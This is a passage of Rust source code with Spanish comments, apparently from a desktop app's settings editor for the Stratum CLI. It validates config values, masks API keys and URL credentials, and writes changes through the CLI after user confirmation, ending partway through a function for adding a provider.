/// La CLI vuelve a validar con el esquema; esto evita mandarle tonterías y
/// fija el tipo (un texto «123» no se convierte en número).
pub fn check_value(spec: &Spec, value: &Value) -> Result<Value, CommandError> {
    let wrong = |what: &str| invalid(format!("«{}»: {what}", spec.label));
    match spec.kind {
        Bool | OptBool => value
            .as_bool()
            .map(Value::Bool)
            .ok_or_else(|| wrong("tiene que ser sí o no.")),
        Enum(options) => match value.as_str() {
            Some(s) if options.contains(&s) => Ok(value.clone()),
            _ => Err(wrong("no es una de las opciones.")),
        },
        Int(min, max) => {
            let n = value
                .as_i64()
                .or_else(|| {
                    value
                        .as_f64()
                        .filter(|f| f.fract() == 0.0 && f.abs() < 1e15)
                        .map(|f| f as i64)
                })
                .ok_or_else(|| wrong("tiene que ser un número entero."))?;
            if n < min || n > max {
                return Err(wrong(&format!("tiene que estar entre {min} y {max}.")));
            }
            Ok(json!(n))
        }
        Num(min, max) => {
            let n = value
                .as_f64()
                .filter(|n| n.is_finite())
                .ok_or_else(|| wrong("tiene que ser un número."))?;
            if n < min || n > max {
                return Err(wrong(&format!("tiene que estar entre {min} y {max}.")));
            }
            Ok(json!(n))
        }
        Text(max) => match value.as_str() {
            Some(s) if clean_text(s, max) => Ok(value.clone()),
            _ => Err(wrong(&format!(
                "tiene que ser un texto de hasta {max} caracteres, sin saltos de línea."
            ))),
        },
        Url => match value.as_str() {
            Some(s)
                if clean_text(s, 512)
                    && (s.starts_with("http://") || s.starts_with("https://"))
                    // Una dirección tapada para enseñarla (`safe_url`) no se escribe de vuelta.
                    && !s.contains('•')
                    && !s.chars().any(char::is_whitespace) =>
            {
                Ok(value.clone())
            }
            _ => Err(wrong("tiene que ser una dirección http:// o https://.")),
        },
        Secret => match value.as_str() {
            Some(s) if clean_text(s, 1024) => Ok(value.clone()),
            _ => Err(wrong("no es un texto válido.")),
        },
        AutoOrInt => match value {
            Value::String(s) if s == "auto" => Ok(value.clone()),
            other => match other.as_i64() {
                Some(n) if (1..=100_000_000).contains(&n) => Ok(json!(n)),
                _ => Err(wrong("tiene que ser «auto» o un número de tokens.")),
            },
        },
        Alias => match value.as_str() {
            Some(s) if is_name(s) => Ok(value.clone()),
            _ => Err(wrong("no es un alias válido.")),
        },
        Color => match value.as_str() {
            Some("terminal") => Ok(value.clone()),
            Some(s)
                if s.len() == 7
                    && s.starts_with('#')
                    && s[1..].chars().all(|c| c.is_ascii_hexdigit()) =>
            {
                Ok(value.clone())
            }
            _ => Err(wrong("tiene que ser «terminal» o un color #RRGGBB.")),
        },
        Folder => match value.as_str() {
            Some("") => Ok(value.clone()),
            Some(s)
                if clean_text(s, 1024)
                    && (s.starts_with("~/")
                        || s.starts_with("~\\")
                        || std::path::Path::new(s).is_absolute()
                        || s.starts_with('/')) =>
            {
                Ok(value.clone())
            }
            _ => Err(wrong("tiene que ser una ruta absoluta o empezar por ~/.")),
        },
        // Se cambia por operaciones (`lists::plan`), nunca escribiendo la lista entera.
        Collection(_) => Err(wrong("se cambia de elemento en elemento.")),
    }
}

/// Una dirección sin credenciales ni parámetros: `user:pass@` y `?query` se tapan.
pub fn safe_url(url: &str) -> String {
    let (head, tail) = match url.split_once("://") {
        Some((scheme, rest)) => (format!("{scheme}://"), rest),
        None => (String::new(), url),
    };
    let (authority, path) = match tail.find('/') {
        Some(i) => (&tail[..i], &tail[i..]),
        None => (tail, ""),
    };
    let authority = match authority.rsplit_once('@') {
        Some((_, host)) => format!("••••@{host}"),
        None => authority.to_string(),
    };
    let path = match path.split_once('?') {
        Some((p, _)) => format!("{p}?••••"),
        None => path.to_string(),
    };
    let authority = match authority.split_once('?') {
        Some((a, _)) => format!("{a}?••••"),
        None => authority,
    };
    clip(&format!("{head}{authority}{path}"), 300)
}

/// Un secreto, como lo ve el webview: si está y de dónde sale. Nunca su valor.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SecretView {
    pub set: bool,
    /// Si es `${VAR}`: el nombre de la variable (no es secreto).
    pub env_var: Option<String>,
}

fn secret_view(raw: Option<&Value>) -> SecretView {
    match raw.and_then(Value::as_str) {
        Some(s) if !s.is_empty() => SecretView {
            set: true,
            env_var: pure_env_ref(s).map(str::to_string),
        },
        _ => SecretView {
            set: false,
            env_var: None,
        },
    }
}

/// Cómo se enseña un valor en la ventana de confirmación.
fn display(kind: Kind, value: Option<&Value>) -> String {
    match value {
        None | Some(Value::Null) => "(sin definir)".into(),
        Some(Value::Bool(b)) => if *b { "sí" } else { "no" }.into(),
        Some(Value::String(s)) if s.is_empty() => "(vacío)".into(),
        Some(Value::String(s)) => match kind {
            Url => safe_url(s),
            _ => clip(s, 200),
        },
        Some(list @ Value::Array(_)) => clip(&lists::display_list(list).unwrap_or_default(), 200),
        Some(other) => clip(&other.to_string(), 200),
    }
}

// ---------------------------------------------------------------------------
// Lo que ve el webview
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct FieldView {
    pub path: String,
    pub label: String,
    pub hint: String,
    pub kind: &'static str,
    pub options: Vec<&'static str>,
    pub min: Option<f64>,
    pub max: Option<f64>,
    pub level: Level,
    /// El valor efectivo (el del fichero o, si no lo fija, el por defecto). `null` en un secreto.
    pub value: Value,
    pub default: Value,
    pub is_default: bool,
    pub restart: Restart,
    pub secret: Option<SecretView>,
    /// Una lista o un mapa: lo que hay (`value` va a `null`).
    pub collection: Option<CollectionView>,
    /// Por qué no se puede editar aquí (usa una variable de entorno, otro tipo…).
    pub locked: Option<String>,
    /// El fichero la fija y se puede quitar, para volver al valor por defecto.
    pub resettable: bool,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SectionView {
    pub id: &'static str,
    pub title: &'static str,
    pub intro: &'static str,
    pub fields: Vec<FieldView>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProviderView {
    pub alias: String,
    pub is_default: bool,
    pub base_url: Option<String>,
    pub model: String,
    pub context_window: Option<i64>,
    pub api_key: SecretView,
    /// Los campos con más de un tramo (`timeouts.idleMs`), por nombre; sin definir, no están.
    pub advanced: BTreeMap<String, Value>,
    /// Ajustes por modelo, o por qué no se editan aquí.
    pub models: Option<CollectionView>,
    pub models_locked: Option<String>,
}

/// Cómo se pinta y de qué nivel es cada campo de un provider (el nombre es la
/// clave desde el provider: `baseUrl`, `timeouts.idleMs`…).
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProviderFieldMeta {
    pub name: String,
    pub label: String,
    pub hint: String,
    pub kind: &'static str,
    pub min: Option<f64>,
    pub max: Option<f64>,
    pub level: Level,
    /// Es opcional: si está puesto, se puede quitar.
    pub resettable: bool,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CliOnlyView {
    pub title: &'static str,
    /// Hay algo definido en el fichero. Nunca se dice qué.
    pub present: bool,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SettingsView {
    pub config_path: String,
    /// `ready` · `readOnly`.
    pub state: &'static str,
    /// Por qué está en solo lectura.
    pub reason: Option<String>,
    /// `ok` · `missing` · `outdated` · `broken` · `newer`.
    pub cli: &'static str,
    pub default_provider: Option<String>,
    pub providers: Vec<ProviderView>,
    pub provider_fields: Vec<ProviderFieldMeta>,
    pub sections: Vec<SectionView>,
    pub cli_only: Vec<CliOnlyView>,
}

fn pointer<'a>(root: &'a Value, segments: &[String]) -> Option<&'a Value> {
    let mut current = root;
    for segment in segments {
        current = current.as_object()?.get(segment)?;
    }
    (!current.is_null()).then_some(current)
}

fn split(path: &str) -> Vec<String> {
    path.split('.').map(str::to_string).collect()
}

fn options_of(kind: Kind) -> Vec<&'static str> {
    match kind {
        Enum(options) => options.to_vec(),
        _ => Vec::new(),
    }
}

fn bounds_of(kind: Kind) -> (Option<f64>, Option<f64>) {
    match kind {
        Int(min, max) => (Some(min as f64), Some(max as f64)),
        Num(min, max) => (Some(min), Some(max)),
        _ => (None, None),
    }
}

/// Por qué un valor del fichero no se puede editar con el formulario.
fn locked_reason(spec: &Spec, raw: Option<&Value>) -> Option<String> {
    let raw = raw?;
    // El de una lista lo dice `lists::view`.
    if matches!(spec.kind, Secret | Collection(_)) {
        return None;
    }
    let env = raw.as_str().is_some_and(|s| s.contains("${"));
    let text_like = matches!(spec.kind, Text(_) | Url | Folder | Alias);
    if env && !text_like {
        return Some("Usa una variable de entorno: edítalo con `stratum config`.".into());
    }
    // Un texto con `${VAR}` se conserva literal: se expande al cargar, no aquí.
    if env {
        return None;
    }
    match check_value(spec, raw) {
        Ok(_) => None,
        Err(_) => {
            Some("Tiene un valor que este editor no entiende: edítalo con `stratum config`.".into())
        }
    }
}

/// ¿Se puede quitar del fichero? No lo que es obligatorio (el provider por
/// defecto y su dirección) ni los campos de un entorno, que sin ellos no existe.
/// Tampoco una lista que solo se refuerza. Vaciar la de hosts sí: quita permisos.
fn can_reset(spec: &Spec) -> bool {
    if let Collection(shape) = spec.kind {
        return shape == Shape::Hosts;
    }
    !matches!(
        spec.path,
        "provider.default" | "provider.providers.*.baseUrl"
    ) && spec.section != "environments"
}

fn field(
    spec: &Spec,
    path: &str,
    label: String,
    raw: &Value,
    defaults: &Value,
    read_only: bool,
) -> FieldView {
    let segments = split(path);
    let from_file = pointer(raw, &segments);
    let default = pointer(defaults, &segments).cloned().unwrap_or(Value::Null);
    let (min, max) = bounds_of(spec.kind);
    let secret = matches!(spec.kind, Secret).then(|| secret_view(from_file));
    let (collection, broken) = match spec.kind {
        Collection(shape) => match lists::view(shape, from_file, &default) {
            Ok(view) => (Some(view), None),
            Err(reason) => (None, Some(reason)),
        },
        _ => (None, None),
    };
    let locked = if read_only {
        None
    } else {
        broken.or_else(|| locked_reason(spec, from_file))
    };
    let hidden = secret.is_some() || matches!(spec.kind, Collection(_));
    let value = if hidden {
        Value::Null
    } else {
        match from_file {
            Some(Value::String(s)) if matches!(spec.kind, Url) => json!(safe_url(s)),
            Some(v) => v.clone(),
            None => default.clone(),
        }
    };
    FieldView {
        path: path.to_string(),
        label,
        hint: spec.hint.to_string(),
        kind: spec.kind.name(),
        options: options_of(spec.kind),
        min,
        max,
        level: spec.level,
        value,
        default: if hidden { Value::Null } else { default },
        is_default: secret.as_ref().map_or(from_file.is_none(), |s| !s.set),
        restart: restart_of(&segments),
        resettable: !read_only && locked.is_none() && from_file.is_some() && can_reset(spec),
        secret,
        collection,
        locked,
    }
}

fn names_in(raw: &Value, path: &str) -> Vec<String> {
    let mut names: Vec<String> = pointer(raw, &split(path))
        .and_then(Value::as_object)
        .map(|m| m.keys().filter(|k| is_name(k)).cloned().collect())
        .unwrap_or_default();
    names.sort();
    names
}

fn provider_fields() -> Vec<ProviderFieldMeta> {
    SPECS
        .iter()
        .filter(|s| s.section == "providers")
        .map(|s| {
            let (min, max) = bounds_of(s.kind);
            ProviderFieldMeta {
                name: s.path.splitn(4, '.').last().unwrap_or_default().to_string(),
                label: s.label.to_string(),
                hint: s.hint.to_string(),
                kind: s.kind.name(),
                min,
                max,
                level: s.level,
                resettable: can_reset(s),
            }
        })
        .collect()
}

/// Arma lo que ve el webview a partir del JSON crudo y los valores por defecto.
pub fn build_view(
    raw: &Value,
    defaults: &Value,
    config_path: &str,
    read_only: Option<(&'static str, String)>,
) -> SettingsView {
    let locked = read_only.is_some();
    let default_provider = pointer(raw, &split("provider.default"))
        .and_then(Value::as_str)
        .map(str::to_string);
    let providers = names_in(raw, "provider.providers")
        .into_iter()
        .map(|alias| {
            let at = |field: &str| split(&format!("provider.providers.{alias}.{field}"));
            let entry = |f: &str| pointer(raw, &at(f));
            let (models, models_locked) =
                match lists::view(Shape::Models, entry("models"), &Value::Null) {
                    Ok(view) => (Some(view), None),
                    Err(reason) => (None, Some(reason)),
                };
            let advanced = provider_fields()
                .into_iter()
                .filter(|f| f.name.contains('.'))
                .filter_map(|f| entry(&f.name).map(|v| (f.name.clone(), v.clone())))
                .collect();
            ProviderView {
                advanced,
                models,
                models_locked,
                is_default: default_provider.as_deref() == Some(alias.as_str()),
                base_url: entry("baseUrl").and_then(Value::as_str).map(safe_url),
                model: entry("model")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .to_string(),
                context_window: entry("contextWindow").and_then(Value::as_i64),
                api_key: secret_view(entry("apiKey")),
                alias,
            }
        })
        .collect();

    let mut sections = Vec::new();
    for (id, title, intro) in SECTIONS {
        let mut fields = Vec::new();
        if *id == "environments" {
            for name in names_in(raw, "environments") {
                for spec in SPECS.iter().filter(|s| s.section == "environments") {
                    let path = spec.path.replace('*', &name);
                    fields.push(field(
                        spec,
                        &path,
                        format!("{name} · {}", spec.label),
                        raw,
                        defaults,
                        locked,
                    ));
                }
            }
        } else {
            for spec in SPECS
                .iter()
                .filter(|s| s.section == *id && !s.path.contains('*'))
            {
                fields.push(field(
                    spec,
                    spec.path,
                    spec.label.to_string(),
                    raw,
                    defaults,
                    locked,
                ));
            }
        }
        if !fields.is_empty() || *id == "environments" {
            sections.push(SectionView {
                id,
                title,
                intro,
                fields,
            });
        }
    }

    let cli_only = CLI_ONLY
        .iter()
        .map(|(title, paths)| CliOnlyView {
            title,
            present: paths.iter().any(|p| {
                if p.contains('*') {
                    let (before, after) = p.split_once(".*.").unwrap_or((p, ""));
                    names_in(raw, before).iter().any(|name| {
                        pointer(raw, &split(&format!("{before}.{name}.{after}"))).is_some()
                    })
                } else {
                    pointer(raw, &split(p)).is_some()
                }
            }),
        })
        .collect();

    let (cli, reason) = match &read_only {
        Some((cli, reason)) => (*cli, Some(reason.clone())),
        None => ("ok", None),
    };
    SettingsView {
        config_path: config_path.to_string(),
        state: if locked { "readOnly" } else { "ready" },
        reason,
        cli,
        default_provider,
        providers,
        provider_fields: provider_fields(),
        sections,
        cli_only,
    }
}

// ---------------------------------------------------------------------------
// Hablar con la CLI
// ---------------------------------------------------------------------------

struct Snapshot {
    raw: Value,
    defaults: Value,
    path: String,
    writable: bool,
}

enum Unusable {
    Missing,
    Outdated,
    Broken(String),
}

fn is_old_cli(stderr: &str) -> bool {
    let lower = stderr.to_lowercase();
    [
        "unknown option",
        "unknown command",
        "too many arguments",
        "excess arguments",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

const UPDATE_CLI: &str =
    "Tu CLI de Stratum es anterior a los ajustes editables: actualiza la CLI (`npm install -g stratum-cli`).";

fn read_snapshot(cli: &dyn CliRunner) -> Result<Snapshot, Unusable> {
    let output = match cli.run(&["config", "list", "--global", "--json"], None) {
        Ok(output) => output,
        Err(CliError::NotFound) => return Err(Unusable::Missing),
        Err(CliError::Timeout) => {
            return Err(Unusable::Broken(
                "La CLI de Stratum no contestó a tiempo.".into(),
            ))
        }
        Err(CliError::Io(e)) => {
            return Err(Unusable::Broken(format!(
                "No se pudo ejecutar la CLI de Stratum: {e}"
            )))
        }
        Err(CliError::Failed { stderr }) if is_old_cli(&stderr) => return Err(Unusable::Outdated),
        Err(CliError::Failed { stderr }) => {
            return Err(Unusable::Broken(if stderr.trim().is_empty() {
                "La CLI de Stratum no pudo leer la configuración.".into()
            } else {
                clip(stderr.trim(), 400)
            }))
        }
    };
    let parsed: Value =
        serde_json::from_str(output.stdout.trim()).map_err(|_| Unusable::Outdated)?;
    if parsed["format"] != json!(1) {
        return Err(Unusable::Outdated);
    }
    let raw = parsed["raw"].clone();
    if !raw.is_object() || !parsed["defaults"].is_object() {
        return Err(Unusable::Outdated);
    }
    // El esquema deja `guardedCommands` vacío: con qué acción empieza cada comando lo
    // dice la CLI aparte. Una que no lo diga deja esa lista sin editar.
    let mut defaults = parsed["defaults"].clone();
    if parsed["guards"].is_object() {
        if let Some(tools) = defaults.get_mut("tools").and_then(Value::as_object_mut) {
            tools.insert("guardedCommands".into(), parsed["guards"].clone());
        }
    }
    Ok(Snapshot {
        raw,
        defaults,
        path: parsed["path"].as_str().unwrap_or_default().to_string(),
        writable: parsed["writable"].as_bool() == Some(true),
    })
}

fn unusable_message(unusable: &Unusable) -> (&'static str, String) {
    match unusable {
        Unusable::Missing => (
            "missing",
            "No se encuentra la CLI de Stratum (`stratum`). Instálala (`npm install -g stratum-cli`) para editar la configuración desde aquí.".into(),
        ),
        Unusable::Outdated => ("outdated", UPDATE_CLI.into()),
        Unusable::Broken(message) => ("broken", message.clone()),
    }
}

/// La config global cruda leída por Rust, solo para enseñarla cuando la CLI no
/// sirve. Tolerante: lo que no se pueda leer es `{}`.
fn read_raw_fallback(path: &Path) -> Value {
    std::fs::read_to_string(path)
        .ok()
        .and_then(|text| {
            serde_json::from_str::<Value>(text.strip_prefix('\u{feff}').unwrap_or(&text)).ok()
        })
        .filter(Value::is_object)
        .unwrap_or_else(|| json!({}))
}

/// Lo que ve el editor ahora. Nunca falla: sin una CLI que sirva, es de solo lectura.
pub fn load_view(cli: &dyn CliRunner, config_path: &Path) -> SettingsView {
    match read_snapshot(cli) {
        Ok(snapshot) if snapshot.writable => build_view(&snapshot.raw, &snapshot.defaults, &snapshot.path, None),
        Ok(snapshot) => build_view(
            &snapshot.raw,
            &snapshot.defaults,
            &snapshot.path,
            Some((
                "newer",
                "El fichero de configuración es de un Stratum más nuevo: no se edita desde aquí. Actualiza Stratum.".into(),
            )),
        ),
        Err(unusable) => {
            let (cli_state, reason) = unusable_message(&unusable);
            build_view(
                &read_raw_fallback(config_path),
                &Value::Null,
                &config_path.to_string_lossy(),
                Some((cli_state, reason)),
            )
        }
    }
}

fn usable(cli: &dyn CliRunner) -> Result<Snapshot, CommandError> {
    match read_snapshot(cli) {
        Ok(snapshot) if snapshot.writable => Ok(snapshot),
        Ok(_) => Err(rejected(
            "El fichero de configuración es de un Stratum más nuevo: no se edita desde aquí.",
        )),
        Err(unusable) => Err(rejected(unusable_message(&unusable).1)),
    }
}

// ---------------------------------------------------------------------------
// Cambiar un ajuste
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ChangeOutcome {
    pub view: SettingsView,
    /// Hubo un cambio que escribir (`false`: ya valía eso).
    pub changed: bool,
    pub restart: Option<Restart>,
}

fn write_failure(failure: CliError, secrets: &[&str]) -> CommandError {
    match failure {
        CliError::Failed { stderr } => rejected(format!(
            "La CLI de Stratum no ha aceptado el cambio y el fichero sigue como estaba: {}",
            scrub(&stderr, secrets)
        )),
        CliError::NotFound => rejected(unusable_message(&Unusable::Missing).1),
        CliError::Timeout => error(
            CommandErrorKind::Unknown,
            "La CLI de Stratum no contestó a tiempo: no se sabe si el cambio llegó a escribirse. Vuelve a abrir Ajustes para comprobarlo.",
        ),
        CliError::Io(e) => error(
            CommandErrorKind::NotSent,
            format!("No se pudo ejecutar la CLI de Stratum: {}", scrub(&e, secrets)),
        ),
    }
}

fn write_value(
    cli: &dyn CliRunner,
    key: &str,
    value: &Value,
    secrets: &[&str],
) -> Result<(), CommandError> {
    cli.run(
        &["config", "set", "--global", "--json", "--stdin", key],
        Some(&value.to_string()),
    )
    .map(|_| ())
    .map_err(|e| write_failure(e, secrets))
}

/// Quita una clave (o un provider entero) del fichero global.
fn unset_value(cli: &dyn CliRunner, key: &str) -> Result<(), CommandError> {
    match cli.run(&["config", "unset", "--global", key], None) {
        Ok(_) => Ok(()),
        // Una CLI sin `config unset` lo toma por `config` a secas y pide un terminal.
        Err(CliError::Failed { stderr })
            if is_old_cli(&stderr) || stderr.contains("interactive menu needs a terminal") =>
        {
            Err(rejected(UPDATE_CLI))
        }
        Err(e) => Err(write_failure(e, &[])),
    }
}

fn changed_while_confirming() -> CommandError {
    rejected("El valor cambió mientras confirmabas. No se ha escrito nada: revisa el valor actual y vuelve a intentarlo.")
}

/// Cambia una clave editable. El nivel B solo se escribe tras confirmar, y si
/// el valor sigue siendo el que se enseñó.
pub fn apply_set(
    cli: &dyn CliRunner,
    confirmer: &dyn Confirmer,
    config_path: &Path,
    key: &str,
    value: &Value,
) -> Result<ChangeOutcome, CommandError> {
    let segments = normalize_key(key)?;
    let Class::Editable(spec) = classify(&segments) else {
        return Err(rejected(
            "Esa clave no se edita desde Desktop: edítala con `stratum config`.",
        ));
    };
    // Una lista se comprueba contra lo que hay; un valor suelto, antes de leer nada.
    let checked = match spec.kind {
        Collection(_) => None,
        _ => Some(check_value(spec, value)?),
    };
    let snapshot = usable(cli)?;
    let before = pointer(&snapshot.raw, &segments).cloned();

    // Lo que se edita ya existe: un alias o un entorno no se crea escribiendo uno de sus campos.
    for (i, part) in spec.path.split('.').enumerate() {
        if part == "*" {
            let parent = segments[..i].join(".");
            if !names_in(&snapshot.raw, &parent).contains(&segments[i]) {
                return Err(invalid("Ese elemento no existe en la configuración."));
            }
        }
    }
    let Some(canonical) = checked else {
        let Collection(shape) = spec.kind else {
            unreachable!("solo una lista llega sin comprobar")
        };
        return apply_collection(
            cli,
            confirmer,
            config_path,
            spec,
            shape,
            key,
            value,
            &snapshot,
        );
    };
    if matches!(spec.kind, Alias)
        && !canonical.as_str().is_some_and(|a| {
            names_in(&snapshot.raw, "provider.providers")
                .iter()
                .any(|n| n == a)
        })
    {
        return Err(invalid("Ese provider no está configurado."));
    }
    if let Some(reason) = locked_reason(spec, before.as_ref()) {
        return Err(rejected(reason));
    }
    if before.as_ref() == Some(&canonical) {
        return Ok(ChangeOutcome {
            view: load_view(cli, config_path),
            changed: false,
            restart: None,
        });
    }

    let new_text = canonical.as_str().unwrap_or("");
    let secrets = [new_text];
    let to_scrub: &[&str] = if matches!(spec.kind, Secret) {
        &secrets
    } else {
        &[]
    };
    if spec.level == Level::B {
        let request = confirm_request(spec, key, &segments, &snapshot, before.as_ref(), &canonical);
        confirmer.confirm(&request)?;
        // Mientras la ventana estaba abierta pudo cambiar (la CLI, otro Desktop, a mano).
        let again = usable(cli)?;
        if pointer(&again.raw, &segments) != before.as_ref() {
            return Err(changed_while_confirming());
        }
    }
    write_value(cli, key, &canonical, to_scrub)?;
    Ok(ChangeOutcome {
        view: load_view(cli, config_path),
        changed: true,
        restart: Some(restart_of(&segments)),
    })
}

/// Un cambio en una lista o un mapa: siempre nivel B, diga lo que diga su ficha.
#[allow(clippy::too_many_arguments)]
fn apply_collection(
    cli: &dyn CliRunner,
    confirmer: &dyn Confirmer,
    config_path: &Path,
    spec: &Spec,
    shape: Shape,
    key: &str,
    op: &Value,
    snapshot: &Snapshot,
) -> Result<ChangeOutcome, CommandError> {
    let segments = split(key);
    let before = pointer(&snapshot.raw, &segments);
    let default = pointer(&snapshot.defaults, &segments);
    let plan = lists::plan(shape, op, before, default.unwrap_or(&Value::Null)).map_err(invalid)?;
    let Some(plan) = plan else {
        return Ok(ChangeOutcome {
            view: load_view(cli, config_path),
            changed: false,
            restart: None,
        });
    };
    confirmer.confirm(&ConfirmRequest {
        label: label_of(spec, &segments),
        key: key.to_string(),
        old: plan.old.map(|old| clip(&old, 200)),
        // Entero: es lo que se confirma, y cada elemento ya tiene su tope.
        new: Some(plan.new),
        note: plan.note,
    })?;
    // Se escribe la clave entera: si algo cambió mientras tanto, se perdería.
    if pointer(&usable(cli)?.raw, &segments) != before {
        return Err(changed_while_confirming());
    }
    let secrets: Vec<&str> = plan.secrets.iter().map(String::as_str).collect();
    write_value(cli, key, &plan.after, &secrets)?;
    Ok(ChangeOutcome {
        view: load_view(cli, config_path),
        changed: true,
        restart: Some(restart_of(&segments)),
    })
}

/// El nombre elegido por la persona que hay en la clave (el alias, el entorno).
fn owner_of(spec: &Spec, segments: &[String]) -> Option<String> {
    let at = spec.path.split('.').position(|p| p == "*")?;
    Some(segments[at].clone())
}

fn label_of(spec: &Spec, segments: &[String]) -> String {
    match owner_of(spec, segments) {
        Some(name) => format!("{} · {name}", spec.label),
        None => spec.label.to_string(),
    }
}

fn confirm_request(
    spec: &Spec,
    key: &str,
    segments: &[String],
    snapshot: &Snapshot,
    before: Option<&Value>,
    after: &Value,
) -> ConfirmRequest {
    let owner = owner_of(spec, segments);
    let label = label_of(spec, segments);
    if matches!(spec.kind, Secret) {
        let what = match (&owner, spec.path.starts_with("provider.")) {
            (Some(name), true) => format!("Se cambiará la clave de API del provider «{name}»."),
            _ => format!("Se cambiará la clave «{}».", spec.label),
        };
        let note = match after.as_str().and_then(pure_env_ref) {
            Some(var) => format!("{what} Se leerá de la variable de entorno {var}."),
            None => format!("{what} El valor no se muestra."),
        };
        return ConfirmRequest {
            label,
            key: key.to_string(),
            old: None,
            new: None,
            note: Some(note),
        };
    }
    let old = match before {
        Some(v) => display(spec.kind, Some(v)),
        None => {
            let default = pointer(&snapshot.defaults, segments);
            format!("{} (por defecto)", display(spec.kind, default))
        }
    };
    ConfirmRequest {
        label,
        key: key.to_string(),
        old: Some(old),
        new: Some(display(spec.kind, Some(after))),
        note: (!spec.hint.is_empty()).then(|| spec.hint.to_string()),
    }
}

/// Quita una clave del fichero para que vuelva a valer el valor por defecto.
/// Mismo nivel que cambiarla: quitar una protección no es más inocuo que apagarla.
pub fn apply_reset(
    cli: &dyn CliRunner,
    confirmer: &dyn Confirmer,
    config_path: &Path,
    key: &str,
) -> Result<ChangeOutcome, CommandError> {
    let segments = normalize_key(key)?;
    let spec = match classify(&segments) {
        Class::Editable(spec) if can_reset(spec) => spec,
        _ => {
            return Err(rejected(
                "Esa clave no se restablece desde Desktop: edítala con `stratum config`.",
            ))
        }
    };
    let snapshot = usable(cli)?;
    let Some(before) = pointer(&snapshot.raw, &segments).cloned() else {
        return Ok(ChangeOutcome {
            view: load_view(cli, config_path),
            changed: false,
            restart: None,
        });
    };
    if let Some(reason) = locked_reason(spec, Some(&before)) {
        return Err(rejected(reason));
    }
    if spec.level == Level::B {
        confirmer.confirm(&reset_request(spec, key, &segments, &snapshot, &before))?;
        let again = usable(cli)?;
        if pointer(&again.raw, &segments) != Some(&before) {
            return Err(changed_while_confirming());
        }
    }
    unset_value(cli, key)?;
    Ok(ChangeOutcome {
        view: load_view(cli, config_path),
        changed: true,
        restart: Some(restart_of(&segments)),
    })
}

fn reset_request(
    spec: &Spec,
    key: &str,
    segments: &[String],
    snapshot: &Snapshot,
    before: &Value,
) -> ConfirmRequest {
    let after = pointer(&snapshot.defaults, segments)
        .cloned()
        .unwrap_or(Value::Null);
    let mut request = confirm_request(spec, key, segments, snapshot, Some(before), &after);
    if matches!(spec.kind, Secret) {
        request.note = Some("Se quitará la clave guardada. Su valor no se muestra.".into());
    } else {
        request.new = Some(format!(
            "{} (por defecto)",
            display(spec.kind, Some(&after))
        ));
    }
    request
}

/// Dónde más se nombra un provider (memoria de sesión, imágenes…): quitarlo no
/// cambia esas claves, y quien confirma tiene que saberlo.
fn mentions_of(raw: &Value, alias: &str) -> Vec<String> {
    fn walk(node: &Value, path: &str, alias: &str, out: &mut Vec<String>) {
        let Some(map) = node.as_object() else { return };
        for (key, value) in map {
            let at = if path.is_empty() {
                key.clone()
            } else {
                format!("{path}.{key}")
            };
            if at == "provider.providers" || at == "provider.default" {
                continue;
            }
            let named = value.as_str() == Some(alias)
                || value
                    .as_array()
                    .is_some_and(|l| l.iter().any(|v| v.as_str() == Some(alias)));
            if named && matches!(key.as_str(), "provider" | "fallback") {
                out.push(at.clone());
            }
            walk(value, &at, alias, out);
        }
    }
    let mut out = Vec::new();
    walk(raw, "", alias, &mut out);
    out
}

/// Quita un provider con todo lo suyo (siempre nivel B: se pierde su clave).
pub fn apply_remove_provider(
    cli: &dyn CliRunner,
    confirmer: &dyn Confirmer,
    config_path: &Path,
    alias: &str,
) -> Result<ChangeOutcome, CommandError> {
    if !is_name(alias) {
        return Err(invalid("Ese alias no es válido."));
    }
    let block = split("provider");
    let entry = split(&format!("provider.providers.{alias}"));
    let snapshot = usable(cli)?;
    let Some(before) = pointer(&snapshot.raw, &entry) else {
        return Err(invalid("Ese provider no está configurado."));
    };
    // Sin filtrar por `is_name`: uno que el editor no enseña también cuenta.
    let count = pointer(&snapshot.raw, &split("provider.providers"))
        .and_then(Value::as_object)
        .map_or(0, Map::len);
    let default = pointer(&snapshot.raw, &split("provider.default")).and_then(Value::as_str);
    let last = count == 1;
    if !last && default == Some(alias) {
        return Err(rejected(
            "Es el provider por defecto: elige antes otro por defecto y vuelve a intentarlo.",
        ));
    }

    let mut note = "Se borran su dirección, su clave de API y sus ajustes por modelo.".to_string();
    if last {
        note.push_str(" Es el único: Stratum se queda sin provider hasta que añadas otro.");
    }
    let mentions = mentions_of(&snapshot.raw, alias);
    if !mentions.is_empty() {
        note.push_str(&format!(
            " Lo siguen nombrando: {}.",
            clip(&mentions.join(", "), 300)
        ));
    }
    let url = before.get("baseUrl").and_then(Value::as_str).unwrap_or("");
    confirmer.confirm(&ConfirmRequest {
        label: format!("Quitar el provider «{alias}»"),
        key: entry.join("."),
        old: Some(safe_url(url)),
        new: Some("(se quita)".into()),
        note: Some(note),
    })?;
    // Todo el bloque: también cuenta que mientras tanto pasara a ser el de por defecto.
    let again = usable(cli)?;
    if pointer(&again.raw, &block) != pointer(&snapshot.raw, &block) {
        return Err(changed_while_confirming());
    }
    // El esquema no admite un bloque `provider` sin ninguno dentro.
    let key = if last {
        "provider".to_string()
    } else {
        entry.join(".")
    };
    unset_value(cli, &key)?;
    Ok(ChangeOutcome {
        view: load_view(cli, config_path),
        changed: true,
        restart: Some(Restart::Session),
    })
}

/// Lo que pide el formulario de «añadir provider».
#[derive(Debug, Clone, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct NewProvider {
    pub alias: String,
    pub base_url: String,
    pub api_key: String,
    pub model: String,
    pub make_default: bool,
}

/// Añade un provider nuevo (siempre nivel B: una dirección y una clave).
pub fn apply_add_provider(
    cli: &dyn CliRunner,
